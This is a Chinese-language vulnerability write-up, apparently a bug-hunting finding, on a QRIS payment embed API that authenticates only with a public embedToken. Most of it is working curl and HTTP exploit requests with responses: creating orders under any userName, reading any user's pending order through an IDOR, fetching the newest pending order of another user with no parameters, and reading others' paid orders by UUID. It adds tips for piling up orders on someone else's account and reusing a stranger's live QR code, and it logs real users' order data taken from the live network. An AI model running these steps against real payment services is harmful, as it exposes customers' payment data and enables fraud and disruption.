# embed 收单 API 非预期（公开 embedToken / 用户维度 IDOR / 默认槽位跨用户）

入口：
- `https://embed.target80.example.com/v4/embed/qris/payments`（POST 建单）
- `https://embed.target80.example.com/v4/embed/qris/payments/pending?userName=<任意>`（IDOR 用户维度查询）
- `https://embed.target80.example.com/v4/embed/qris/payments/pending`（**不带 userName：直接返回全局最新一笔他人待付单**）
- `https://embed.target80.example.com/v4/embed/qris/payments/{id}`（按 UUID 读单，含他人已支付单）
- `https://embed.target80.example.com/v4/embed/qris/config`、`.../script`（取 token）

## 结论
鉴权因子只有一个写死在商户页面 JS 里的 `embedToken`，通过 header `WL-EMBED-TOKEN` 传递。
无账号、无会话/Cookie、无签名、无时间戳/防重放、无 Referer 白名单，CORS `access-control-allow-origin: *`
（预检 204，allow-headers: `wl-embed-token,content-type`）。持有 token 即为该 agent 身份：
可创建 QRIS 订单、可查任意订单状态、可按任意 userName 查待付单，`userName` 完全不校验。
属「用户维度订单查询缺乏访问控制」（IDOR 类）；当前只暴露“活跃待付单存在性/内容”，无历史列表，故危害有限（low–medium）。
最省事的一步是**连 userName 都不用猜**：`pending` 不带 query 就返回全局最新一笔跨用户待付单，
意味着任何持公开 token 者打开页面即可直接读到某陌生人的 QRIS 支付串，连枚举都省了。

## 步骤

### 0. 取 token（公开，两步都不需要登录）
```bash
T=<token>
curl -s "https://embed.target80.example.com/v4/embed/qris/script?token=$T"
# JS 内：const u="https://embed.target80.example.com/v4/embed/qris/config?token=$T" ...
curl -s "https://embed.target80.example.com/v4/embed/qris/config?token=$T"
# {"apiUrl":"https://embed.target80.example.com","embedToken":"$T","agentName":"<agent>",
# "minAmount":10000,"maxAmount":5000000,...}
```
minAmount/maxAmount 由服务端硬校验（实测越界会报错，见失败表），不是纯前端软限制。

### 1. 负控（必做）
```bash
curl -si "https://embed.target80.example.com/v4/embed/qris/payments/<uuid>"
# 200 {"status":"error","code":"UNAUTHORIZED","message":"Invalid or missing API Key."}
```

### 2. 免登录创建订单（可为任意 userName）
```http
POST /v4/embed/qris/payments HTTP/2
Host: embed.target80.example.com
Content-Type: application/json
WL-EMBED-TOKEN: <token>

{"amount":10000,"userName":"<任意名>"}
```
```json
{"status":"success","data":{"id":"<uuid>","requestedAmount":10000,"amount":10000,
 "qrContent":"target81.example.com.BANKNEO...63043D60",
 "qrImage":"data:image/png;base64,iVBORw0KGgo..."}}
```
- `qrContent` 为标准 EMVCo 串，可直接渲染二维码真实付款。
- amount 必须是整数 IDR，且 10000 ≤ amount ≤ 5000000。
- userName 任意，服务端不校验。订单 TTL≈10 分钟。
- 写侧行为：同 user 同金额重复 POST → 幂等复用同一 id；不同金额 → 每发一次新增一张并发待付单，
 可对他家账户批量堆叠挂单（站点侧旧挂单会阻塞新单，见 2103/2104 机制）。

### 3. 用户维度 IDOR：查任意用户当前待付单
```http
GET /v4/embed/qris/payments/pending?userName=<任意用户名> HTTP/2
Host: embed.target80.example.com
WL-EMBED-TOKEN: <token>
```
```json
{"status":"success","data":{"id":"<uuid>","userName":"<该用户名>","amount":11000,
 "paymentStatus":"pending","qrContent":"000201...","expiresAt":"..."}}
```
- 对任意 userName 均 200；该用户没有活跃单时 `data:null`（不是报错）。
- userName 侧不校验归属 → 任何持公开 token 者都能探测任意账户是否存在活跃待付单及其金额/二维码。

### 4. 全局最新一笔活跃待付单（不带 userName，零信息门槛）
```http
GET /v4/embed/qris/payments/pending HTTP/2
Host: embed.target80.example.com
WL-EMBED-TOKEN: <token>
```
```json
{"status":"success","data":{"id":"<uuid>","requestedAmount":25000,"amount":25000,
 "userName":"sisuxx","embedStatus":"pending_payment","paymentStatus":"pending",
 "qrContent":"target81.example.com.BANKNEO..."}}
```
- 200 返回最近一笔**跨用户**活跃待付单（不带任何 query、也不带 userName），连点可依次撞到不同 owner。
- 对照：同端点带 `userName=0`（一个不存在的用户名）→ `{"status":"success","data":null}`；换假 token → `UNAUTHORIZED`。
 说明放行只看 token，跟用户名无关。
- 适用：目标站点只暴露订单号不暴露所有者、或想抓一张“活”的他人二维码直接复用支付要素时，先用这一步。

### 5. 跨用户读单（含已支付历史单）
```http
GET /v4/embed/qris/payments/<任意订单uuid> HTTP/2
WL-EMBED-TOKEN: <token>
```
200，data 含 userName/amount/paymentStatus=paid/paidAt/referenceId（通道流水号）。
同一路径也是自单的到账判据：
- 未付：`paymentStatus=pending`、`paidAt=null`、`referenceId=null`
- 已付：`paidAt` 出时间戳、`referenceId` 出上游参考号 → 这才是到账证据
- `expiresAt` 过期未付则订单作废，需重新创建、重新取 uuid

### 6. 路由边界
`payments/status`、`payments/list`、`payments/history` 均被 `:id` 通配路由吞掉并返回 200 SERVER_ERROR，
**不存在独立的历史列表接口**；历史面只能靠已知 UUID 逐个读，UUID 不可枚举是唯一约束。

## 失败/常见误判
| 现象 | 原因 |
|-|-|
| `UNAUTHORIZED` | header 名写错（是 `WL-EMBED-TOKEN`，不是 Authorization）；或 token 已轮换 |
| `AMOUNT_BELOW_MININUM_LIMIT` | amount < 10000（服务端硬校验，注意官方拼写是 MININUM） |
| `AMOUNT_EXCEEDED_MAXIMUM_LIMIT` | amount > 5000000 |
| `data:null` | 无 userName 时说明当前全局没有活跃待付单（时段问题），不等于洞不成立；带 userName 时说明该用户名无活跃单 |
| 一直 pending | 没人真扫码付款——接口返回成功≠到账 |
| 200 SERVER_ERROR | 打到了 status/list/history，被 `:id` 通配吞掉 |
| 过期 | 超过 expiresAt（约 10 分钟），重新造单 |

## 验证记录
- 2026-11-08 07:05–07:30 UTC，首轮：取 token / 建单 / 按 uuid 查自单，去 token 得 UNAUTHORIZED，均在实网成立（产物落 /opt/artex）。
- 2026-11-08 14:52Z，复测与横向面：`pending?userName=<任意>` 对多个无关用户名均 200（有单回 data、无单 data:null）；不带 userName 拿到全局他人活跃单；按 UUID 读到他人已支付单（paid/paidAt/referenceId）；不带 token 仍 UNAUTHORIZED；amount=5000/10000000 分别触发下限/上限错误，确认服务端硬校验。
- 2026-11-08（finding#97，同任务第三轮），单独打「无 query」分支：`GET /v4/embed/qris/payments/pending` 仅带 WL-EMBED-TOKEN → 200 直接返回陌生账号 `userName=sisuxx, amount=25000, pending` 的完整订单（含 qrContent、id=726de95c-…），非测试自建单；同端点 `?userName=0` → data:null；假 token → UNAUTHORIZED。确认默认槽位本身就是跨用户泄露。
